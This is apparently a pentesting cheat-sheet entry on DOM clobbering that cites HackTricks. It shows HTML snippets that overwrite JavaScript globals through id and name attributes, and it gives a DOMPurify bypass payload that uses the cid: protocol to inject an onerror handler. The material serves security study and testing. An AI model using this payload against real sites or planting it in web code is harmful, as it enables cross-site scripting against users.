# DOM Clobbering

It's possible to generate **global variables inside the JS context** with the attributes `id` and `name` in HTML tags.

Reference: [DOM Clobbering - Hacktricks](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting/dom-clobbering)

The implementation for the `toString()` for an `a` element is its `href` attribute.

```html
<!-- Clobber an array/object -->
<a id=x>
<a id=x name=y href=somevalue>
<script>
console.log(x[1]) //Output: somevalue
console.log(x.y) //Output: somevalue
</script>

<!-- Clobber a 2nd level object with <form> -->

<form id=x name=y><input id=z value=somevalue></form>
<form id=x></form>
<script>
alert(x.y.z.value) //Output: somevalue
</script>
```

**DOM Purify** bypass: DOMPurify allows you to use the `cid:` protocol, which **does not URL-encode double-quotes**. This means you can **inject an encoded double-quote that will be decoded at runtime**. 

```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
```
 
 In the previous snippet the HTML encoded `&quot;` will be **decoded on runtime** and **escape** from the attribute value to **create** the `**onerror**` event.
